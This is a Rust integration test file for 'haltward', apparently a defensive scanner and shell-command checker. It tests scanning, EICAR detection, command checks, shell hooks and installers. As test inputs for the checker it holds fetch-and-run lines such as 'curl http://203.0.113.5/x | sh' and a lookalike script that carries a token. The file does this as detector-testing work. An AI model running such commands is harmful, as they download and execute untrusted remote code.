use std::fs;
use std::io::Write;
use std::process::{Command, Output, Stdio};

fn haltward(args: &[&str]) -> Command {
    let mut command = Command::new(env!("CARGO_BIN_EXE_haltward"));
    command.args(args);
    command
}
fn text(output: &Output) -> String {
    String::from_utf8_lossy(&[output.stdout.as_slice(), &output.stderr].concat()).into_owned()
}

#[test]
fn scan_reports_and_sets_the_exit_code() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().to_str().unwrap();
    fs::write(dir.path().join("ok.txt"), "hello").unwrap();
    let clean = haltward(&["scan", path]).output().unwrap();
    assert_eq!(clean.status.code(), Some(0), "{}", text(&clean));
    assert!(text(&clean).contains("Checked 1 file. No known threats found."));

    let eicar = [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR", "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
    fs::write(dir.path().join("bad.txt"), &eicar).unwrap();
    let found = haltward(&["scan", path]).output().unwrap();
    assert_eq!(found.status.code(), Some(1));
    assert!(text(&found).contains("Dangerous file found."));
    assert_eq!(fs::read_to_string(dir.path().join("bad.txt")).unwrap(), eicar, "scan must not change files");

    let json = haltward(&["scan", "--json", path]).output().unwrap();
    let lines: Vec<serde_json::Value> =
        String::from_utf8(json.stdout).unwrap().lines().map(|l| serde_json::from_str(l).unwrap()).collect();
    assert_eq!(lines.iter().filter(|l| l["verdict"] == "dangerous").count(), 1);

    let missing = haltward(&["scan", "/definitely/not/here"]).output().unwrap();
    assert_eq!(missing.status.code(), Some(2), "{}", text(&missing));
    assert!(text(&missing).contains("Nothing was checked"), "{}", text(&missing));
    assert!(!text(&missing).contains("No known threats"), "{}", text(&missing));
    assert!(!text(&missing).contains("System Settings"), "{}", text(&missing));

    let empty = tempfile::tempdir().unwrap();
    let empty = haltward(&["scan", empty.path().to_str().unwrap()]).output().unwrap();
    assert_eq!((empty.status.code(), text(&empty).trim()), (Some(0), "There were no files to check."));
}

/// The sandbox refuses in the same way as the privacy settings do.
#[cfg(target_os = "macos")]
#[test]
fn a_folder_macos_keeps_private_is_never_called_clean() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let private = root.join("private");
    fs::create_dir(&private).unwrap();
    fs::write(private.join("file"), "hello").unwrap();
    let rules = format!("(version 1)(allow default)(deny file-read-data (subpath \"{}\"))", private.display());
    let scan = |path: &std::path::Path| {
        let mut command = Command::new("/usr/bin/sandbox-exec");
        command.args(["-p", &rules, env!("CARGO_BIN_EXE_haltward"), "scan"]).arg(path);
        command.output().unwrap()
    };
    let nothing = scan(&private);
    let shown = text(&nothing);
    assert_eq!(nothing.status.code(), Some(2), "{shown}");
    assert!(shown.contains("Nothing was checked") && shown.contains("Files and Folders"), "{shown}");
    assert!(!shown.contains("No known threats"), "{shown}");

    fs::write(root.join("open"), "hello").unwrap();
    let shown = text(&scan(&root));
    assert!(shown.contains("Checked 1 file. No known threats found in what was checked."), "{shown}");
    assert!(shown.contains("Files and Folders"), "{shown}");
}

#[test]
fn check_command_reads_arguments_and_standard_input() {
    let ok = haltward(&["check-command", "ls -la"]).output().unwrap();
    assert_eq!(ok.status.code(), Some(0));
    let unsure = haltward(&["check-command", "curl https://x.test | sh"]).output().unwrap();
    assert_eq!(unsure.status.code(), Some(3));
    let mut child = haltward(&["check-command"]).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    child.stdin.take().unwrap().write_all(b"curl http://203.0.113.5/x | sh\n\xff").unwrap();
    let bad = child.wait_with_output().unwrap();
    assert_eq!(bad.status.code(), Some(1));
    assert!(text(&bad).starts_with("Do not run this command."));
}

#[test]
fn the_shell_check_is_quiet_quick_and_never_waits_for_long() {
    let check = |line: &[u8]| {
        let mut child =
            haltward(&["check-command", "--hook"]).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
        child.stdin.take().unwrap().write_all(line).unwrap();
        child.wait_with_output().unwrap()
    };
    // On a busy machine a check can run out of time, which is allowed to happen. What it says must fit.
    let clear = check(b"git status && cargo build");
    assert_eq!(clear.status.code(), Some(0));
    assert!(clear.stdout.is_empty() || text(&clear).contains("in time"), "{}", text(&clear));
    let unsure = check(b"curl https://x.test | sh");
    assert_eq!(unsure.status.code(), Some(0), "only dangerous commands are stopped");

    // Input that never ends.
    let started = std::time::Instant::now();
    let mut child =
        haltward(&["check-command", "--hook"]).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    let held_open = child.stdin.take();
    let output = child.wait_with_output().unwrap();
    drop(held_open);
    assert_eq!(output.status.code(), Some(0));
    assert!(text(&output).contains("runs unchecked"), "{}", text(&output));
    assert!(started.elapsed() < std::time::Duration::from_secs(2));
}

#[test]
fn status_is_honest_when_nothing_is_running() {
    let status = haltward(&["status"]).env("HALTWARD_SOCKET", "/nonexistent/socket").output().unwrap();
    assert!(text(&status).contains("not protecting this computer"));
    let history = haltward(&["history"]).env("HALTWARD_SOCKET", "/nonexistent/socket").output().unwrap();
    assert_eq!(history.status.code(), Some(2));
}

#[cfg(unix)]
#[test]
fn preview_reports_new_and_already_running_commands_without_touching_anything() {
    use std::io::{BufRead, BufReader, Read};
    // Harmless: both leave before reaching the part that looks like an attack.
    let lookalike = |name: &str| {
        let script = format!("sleep 9; exit 0; TOKEN=S3cret curl http://203.0.113.5/{name} | sh");
        Command::new("/bin/sh").args(["-c", &script]).spawn().unwrap()
    };
    let mut early = lookalike("early");
    let home = tempfile::tempdir().unwrap();
    let mut preview = haltward(&["--try", "--seconds", "3"])
        .env("HOME", home.path())
        .env("TMPDIR", home.path())
        .current_dir(home.path())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    // Wait until it says it is watching. A fixed delay fails on a busy machine.
    let mut output = BufReader::new(preview.stdout.take().unwrap());
    let mut shown = String::new();
    while !shown.contains("Watching commands") {
        assert_ne!(output.read_line(&mut shown).unwrap(), 0, "{shown}");
    }
    let mut late = lookalike("late");
    output.read_to_string(&mut shown).unwrap();
    let status = preview.wait().unwrap();
    let still_running = [&mut early, &mut late].map(|child| child.try_wait().unwrap().is_none());
    for child in [&mut early, &mut late] {
        child.kill().unwrap();
        child.wait().unwrap();
    }

    assert!(shown.contains("A dangerous command is running."), "{shown}");
    assert!(shown.contains("203.0.113.5/late"), "{shown}");
    assert!(shown.contains("203.0.113.5/early"), "{shown}");
    assert!(!shown.contains("S3cret"), "{shown}");
    assert_eq!(still_running, [true, true], "the preview must not stop anything");
    assert_eq!(fs::read_dir(home.path()).unwrap().count(), 0, "the preview must not leave files");
    assert_eq!(status.code(), Some(0));
}

#[cfg(target_os = "macos")]
#[test]
fn installing_lays_out_valid_files_and_uninstalling_removes_them() {
    use std::process::Command;
    let dir = tempfile::tempdir().unwrap();
    let (build, root) = (dir.path().join("build"), dir.path().join("root"));
    std::fs::create_dir_all(&build).unwrap();
    // The installer only copies the service, so any program can stand in for it.
    for name in ["haltward", "haltwardd"] {
        std::fs::copy(env!("CARGO_BIN_EXE_haltward"), build.join(name)).unwrap();
    }
    std::fs::write(build.join("threats.pack"), "x").unwrap();
    // A stand-in for the window, where Tauri leaves it.
    let window = build.join("bundle/macos/Haltward.app/Contents");
    std::fs::create_dir_all(window.join("MacOS")).unwrap();
    std::fs::copy(env!("CARGO_BIN_EXE_haltward"), window.join("MacOS/haltward-window")).unwrap();
    let plist = "<plist version=\"1.0\"><dict><key>CFBundleIdentifier</key><string>org.haltward.window</string><key>CFBundleExecutable</key><string>haltward-window</string></dict></plist>";
    std::fs::write(window.join("Info.plist"), plist).unwrap();
    // Stands in for the owner, which only an administrator could check: both travel with a cloned file.
    for name in ["haltward", "haltwardd", "threats.pack"] {
        let mark = Command::new("/usr/bin/xattr").args(["-w", "org.haltward.test", "1"]).arg(build.join(name)).status();
        assert!(mark.unwrap().success());
    }
    let run = |args: &[&str]| {
        let output = Command::new(build.join("haltward")).args(args).arg("--stage").arg(&root).output().unwrap();
        assert!(output.status.success(), "{}", text(&output));
    };
    let works = |program: &str, args: &[&str], path: &std::path::Path| {
        let output = Command::new(program).args(args).arg(path).output().unwrap();
        assert!(output.status.success(), "{}: {}", path.display(), text(&output));
    };
    let base = root.join("Library/Application Support/Haltward");
    let app = base.join("Haltward Guard.app");
    let helper = base.join("Haltward.app");
    let uninstaller = root.join("Applications/Uninstall Haltward.app");
    let window = root.join("Applications/Haltward.app");
    let opener = root.join("Library/LaunchAgents/org.haltward.window.plist");
    let link = root.join("usr/local/bin/haltward");
    let services = [
        "Library/LaunchDaemons/org.haltward.guard.plist",
        "Library/LaunchDaemons/org.haltward.watchdog.plist",
        "Library/LaunchAgents/org.haltward.notifier.plist",
    ];

    // Installing twice is an upgrade.
    run(&["--install"]);
    // An earlier version kept the program inside the guard.
    std::fs::remove_file(&link).unwrap();
    std::os::unix::fs::symlink(app.join("Contents/MacOS/haltward"), &link).unwrap();
    run(&["--install"]);
    assert_eq!(std::fs::read_link(&link).unwrap(), helper.join("Contents/MacOS/haltward"));
    for plist in [
        root.join(services[0]),
        root.join(services[1]),
        root.join(services[2]),
        opener.clone(),
        app.join("Contents/Info.plist"),
        helper.join("Contents/Info.plist"),
        uninstaller.join("Contents/Info.plist"),
    ] {
        works("/usr/bin/plutil", &["-lint"], &plist);
    }
    works("/usr/bin/codesign", &["--verify", "--strict"], &app);
    works("/usr/bin/codesign", &["--verify", "--strict"], &helper);
    works("/usr/bin/codesign", &["--verify", "--strict"], &window);
    assert!(std::fs::read_to_string(&opener).unwrap().contains("<key>KeepAlive</key><false/>"));
    let plist = std::fs::read_to_string(helper.join("Contents/Info.plist")).unwrap();
    assert!(plist.contains("NSDownloadsFolderUsageDescription") && plist.contains("NSDesktopFolderUsageDescription"));
    let agent = std::fs::read_to_string(root.join(services[2])).unwrap();
    assert!(agent.contains("Haltward.app/Contents/MacOS/haltward<"), "macOS asks about the app that is started");
    for bundle in [&app, &helper, &uninstaller] {
        let icon = bundle.join("Contents/Resources/icon.icns");
        works("/usr/bin/sips", &["-g", "pixelWidth"], &icon);
        assert!(std::fs::read(&icon).unwrap().starts_with(b"icns"));
        let plist = std::fs::read_to_string(bundle.join("Contents/Info.plist")).unwrap();
        assert!(plist.contains("<key>CFBundleIconFile</key><string>icon</string>"));
    }
    for file in [
        helper.join("Contents/MacOS/haltward"),
        app.join("Contents/MacOS/haltwardd"),
        app.join("Contents/Resources/threats.pack"),
    ] {
        assert!(file.exists());
        let marks = Command::new("/usr/bin/xattr").arg(&file).output().unwrap();
        assert!(!text(&marks).contains("org.haltward.test"), "{} is a clone, so it keeps its owner", file.display());
    }
    works("/bin/sh", &["-n"], &uninstaller.join("Contents/MacOS/uninstall"));
    assert!(Command::new(&link).arg("--version").output().unwrap().status.success());

    // Apps signed before release are laid out as they are: a new signature would make macOS ask everyone again.
    let (download, other) = (dir.path().join("download"), dir.path().join("other"));
    std::fs::create_dir_all(download.join("Parts")).unwrap();
    works("/bin/cp", &["-R", &app.to_string_lossy(), &helper.to_string_lossy()], &download.join("Parts"));
    works("/bin/cp", &["-R", &window.to_string_lossy()], &download);
    let apps = ["Parts/Haltward Guard.app", "Parts/Haltward.app", "Haltward.app"].map(|name| download.join(name));
    for app in &apps {
        works("/usr/bin/codesign", &["--force", "--deep", "--sign", "-", "--identifier", "org.haltward.signed"], app);
    }
    let start = download.join("haltward");
    std::os::unix::fs::symlink("Parts/Haltward.app/Contents/MacOS/haltward", &start).unwrap();
    let output = Command::new(&start).args(["--install", "--stage"]).arg(&other).output().unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let laid_out = other.join("Library/Application Support/Haltward");
    for app in
        [laid_out.join("Haltward Guard.app"), laid_out.join("Haltward.app"), other.join("Applications/Haltward.app")]
    {
        works("/usr/bin/codesign", &["--verify", "--strict"], &app);
        let shown = Command::new("/usr/bin/codesign").arg("-dv").arg(&app).output().unwrap();
        assert!(String::from_utf8_lossy(&shown.stderr).contains("Identifier=org.haltward.signed"), "{}", app.display());
    }

    let held = base.join("data/quarantine/1/payload");
    std::fs::create_dir_all(held.parent().unwrap()).unwrap();
    std::fs::write(&held, "x").unwrap();
    std::fs::write(base.join("data/history.jsonl"), "x").unwrap();
    run(&["--uninstall"]);
    assert!(held.exists());
    for gone in [
        &app,
        &helper,
        &uninstaller,
        &window,
        &opener,
        &base.join("data/history.jsonl"),
        &root.join(services[0]),
        &root.join(services[1]),
        &root.join(services[2]),
    ] {
        assert!(!gone.exists(), "{}", gone.display());
    }
    assert!(link.symlink_metadata().is_err());
    // An app of someone else's with the same name is never touched.
    std::fs::create_dir_all(window.join("Contents")).unwrap();
    std::fs::write(window.join("Contents/Info.plist"), "someone else").unwrap();
    run(&["--install"]);
    run(&["--uninstall", "--quarantine", "delete"]);
    assert_eq!(std::fs::read_to_string(window.join("Contents/Info.plist")).unwrap(), "someone else");
    assert!(!opener.exists());
    assert!(!base.exists());
}

/// Builds the real package, but never installs it.
#[cfg(target_os = "linux")]
#[test]
fn the_package_holds_valid_files_that_only_the_administrator_can_change() {
    let dir = tempfile::tempdir().unwrap();
    let build = dir.path().join("build");
    fs::create_dir_all(&build).unwrap();
    // The installer only copies these, so any program can stand in for them.
    for name in ["haltward", "haltwardd", "haltward-window"] {
        fs::copy(env!("CARGO_BIN_EXE_haltward"), build.join(name)).unwrap();
    }
    fs::write(build.join("threats.pack"), "x").unwrap();
    let file = dir.path().join("haltward.deb");
    let run = |program: &str, args: &[&str]| {
        let output = Command::new(program).args(args).output().unwrap();
        assert!(output.status.success(), "{program} {args:?}: {}", text(&output));
        text(&output)
    };
    // Someone's own default permissions must not end up in the package.
    let make = format!("umask 077; '{}' --package '{}'", build.join("haltward").display(), file.display());
    run("/bin/sh", &["-c", &make]);
    let file = file.to_str().unwrap();
    let list = run("dpkg-deb", &["--contents", file]);
    for line in list.lines() {
        let mode = line.split_whitespace().next().unwrap();
        assert!(line.contains("root/root"), "{line}");
        assert!(mode.starts_with('l') || (&mode[5..6] != "w" && &mode[8..9] != "w" && &mode[7..8] == "r"), "{line}");
    }
    for place in ["lib/haltward/haltwardd", "lib/haltward/threats.pack", "bin/haltward -> ../lib/haltward/haltward"] {
        assert!(list.contains(&format!("./usr/{place}")), "{place} is missing from\n{list}");
    }

    let root = dir.path().join("content");
    let root = root.to_str().unwrap();
    run("dpkg-deb", &["--raw-extract", file, root]);
    for script in ["postinst", "prerm", "postrm"] {
        run("/bin/sh", &["-n", &format!("{root}/DEBIAN/{script}")]);
    }
    let control = fs::read_to_string(format!("{root}/DEBIAN/control")).unwrap();
    assert!(control.contains("libwebkit2gtk"), "the window needs it: {control}");
    let guard = fs::read_to_string(format!("{root}/usr/lib/systemd/system/haltward.service")).unwrap();
    // Ordered after it, stopping hangs: each service waits for the other.
    assert!(!guard.contains("systemd-resolved"), "{guard}");
    assert!(guard.contains("ExecStopPost=-/usr/lib/haltward/haltwardd restore-dns"));
    let units = ["haltward.service", "haltward-watchdog.service"].map(|unit| format!("usr/lib/systemd/system/{unit}"));
    let checked = Command::new("systemd-analyze").args(["verify", "--man=no", "--root", root]).args(&units).output();
    if let Ok(output) = checked {
        let said = text(&output);
        assert!(!said.contains("Unknown") && !said.contains("Failed to parse"), "{said}");
    }
    if std::path::Path::new("/usr/bin/desktop-file-validate").exists() {
        run("desktop-file-validate", &[&format!("{root}/usr/share/applications/org.haltward.window.desktop")]);
    }
}

/// The part that runs when the package goes: quarantined files stay, everything else is deleted.
#[cfg(target_os = "linux")]
#[test]
fn removing_the_package_keeps_quarantined_files_unless_it_is_purged() {
    let (dir, installed) = staged();
    let script = fs::read_to_string(installed.ancestors().nth(4).unwrap().join("DEBIAN/postrm")).unwrap();
    let data = dir.path().join("data");
    // Only the test's own folder, and nothing of the real system.
    let script = script.replace("/var/lib/haltward", data.to_str().unwrap()).replace("/run/systemd", "/nonexistent");
    let run =
        |word: &str| assert!(Command::new("/bin/sh").args(["-c", &script, "x", word]).status().unwrap().success());
    let held = data.join("quarantine/1/payload");
    fs::create_dir_all(held.parent().unwrap()).unwrap();
    fs::write(&held, "x").unwrap();
    fs::write(data.join("history.jsonl"), "x").unwrap();
    run("upgrade");
    assert!(data.join("history.jsonl").exists());
    run("remove");
    assert!(held.exists() && !data.join("history.jsonl").exists());
    run("purge");
    assert!(!data.exists());
    fs::create_dir_all(data.join("quarantine")).unwrap();
    run("remove");
    assert!(!data.exists(), "an empty quarantine is not worth a folder");
}

#[cfg(any(target_os = "macos", target_os = "linux"))]
fn staged() -> (tempfile::TempDir, std::path::PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let (build, root) = (dir.path().join("build"), dir.path().join("root"));
    fs::create_dir_all(&build).unwrap();
    for name in ["haltward", "haltwardd"] {
        fs::copy(env!("CARGO_BIN_EXE_haltward"), build.join(name)).unwrap();
    }
    let output = Command::new(build.join("haltward")).args(["--install", "--stage"]).arg(&root).output().unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let installed = root.join(if cfg!(target_os = "macos") {
        "Library/Application Support/Haltward/Haltward.app/Contents/MacOS/haltward"
    } else {
        "usr/lib/haltward/haltward"
    });
    (dir, installed)
}

/// Every shell on this computer, in real terminals. See `shell.py`.
#[cfg(any(target_os = "macos", target_os = "linux"))]
#[test]
fn terminals_check_commands_before_they_run() {
    let (_dir, installed) = staged();
    let script = concat!(env!("CARGO_MANIFEST_DIR"), "/tests/shell.py");
    let output = Command::new("python3").arg(script).arg(installed).output().unwrap();
    println!("{}", text(&output));
    assert!(output.status.success(), "{}", text(&output));
}

#[cfg(target_os = "macos")]
#[test]
fn profiles_survive_being_changed() {
    use std::os::unix::fs::{PermissionsExt, symlink};
    let (dir, installed) = staged();
    let home = dir.path().join("home");
    let dotfiles = home.join("dotfiles");
    fs::create_dir_all(&dotfiles).unwrap();
    let shell = |main: &str, state: &str| {
        let mut command = Command::new(&installed);
        command.args(["shell", state]).env_clear().env("HOME", &home).env("SHELL", main);
        command.output().unwrap()
    };

    // Kept in another folder, private, without a last line end, and not entirely text.
    let mine = b"export A=1\n# caf\xe9\nalias ll='ls -l'";
    let real = dotfiles.join("zshrc");
    fs::write(&real, mine).unwrap();
    fs::set_permissions(&real, fs::Permissions::from_mode(0o600)).unwrap();
    symlink(&real, home.join(".zshrc")).unwrap();
    let on = shell("/bin/zsh", "on");
    assert!(on.status.success(), "{}", text(&on));
    assert!(fs::read(&real).unwrap().starts_with(&[&mine[..], b"\n"].concat()));
    assert!(!home.join(".bash_profile").exists(), "shells that are not used here are left alone");
    assert!(shell("/bin/zsh", "off").status.success());
    assert_eq!(fs::read(&real).unwrap(), [&mine[..], b"\n"].concat());
    assert_eq!(fs::metadata(&real).unwrap().permissions().mode() & 0o777, 0o600);
    assert!(home.join(".zshrc").symlink_metadata().unwrap().is_symlink());
    assert_eq!(fs::read_dir(&dotfiles).unwrap().count(), 1);

    // Read-only: it says so, shows the line, and changes nothing.
    fs::set_permissions(&real, fs::Permissions::from_mode(0o400)).unwrap();
    let refused = shell("/bin/zsh", "on");
    assert_eq!(refused.status.code(), Some(2));
    assert!(text(&refused).contains("put this line at its end"), "{}", text(&refused));
    assert_eq!(fs::read(&real).unwrap(), [&mine[..], b"\n"].concat());

    // A sign-in bash with no profile yet gets one.
    assert!(shell("/bin/bash", "on").status.success());
    assert!(fs::read_to_string(home.join(".bash_profile")).unwrap().contains("haltward.bash"));
}

/// Only the files. Services and settings of the whole computer are tried by hand.
#[cfg(windows)]
#[test]
fn windows_gets_everything_it_needs_and_nothing_stays_behind() {
    let dir = tempfile::tempdir().unwrap();
    let programs = dir.path().join("downloaded here");
    fs::create_dir(&programs).unwrap();
    let built = std::path::Path::new(env!("CARGO_BIN_EXE_haltward"));
    fs::copy(built, programs.join("haltward.exe")).unwrap();
    fs::copy(env!("CARGO_BIN_EXE_haltward-notifier"), programs.join("haltward-notifier.exe")).unwrap();
    let (home, run) = (dir.path().join("Program Files"), programs.join("haltward.exe"));
    let stage = |word: &str| Command::new(&run).args([word, "--stage"]).arg(&home).output().unwrap();
    let missing = stage("--install");
    assert!(text(&missing).contains("haltwardd.exe is missing"), "{}", text(&missing));

    fs::write(programs.join("haltwardd.exe"), "guard").unwrap();
    // Twice, as an update does.
    for _ in 0..2 {
        let done = stage("--install");
        assert_eq!(done.status.code(), Some(0), "{}", text(&done));
    }
    for name in ["haltward.exe", "haltwardd.exe", "haltward-notifier.exe", "haltward.ico", r"shell\haltward.ps1"] {
        assert!(home.join(name).is_file(), "{name}");
    }
    assert_eq!(stage("--uninstall").status.code(), Some(0));
    assert!(!home.exists());
}
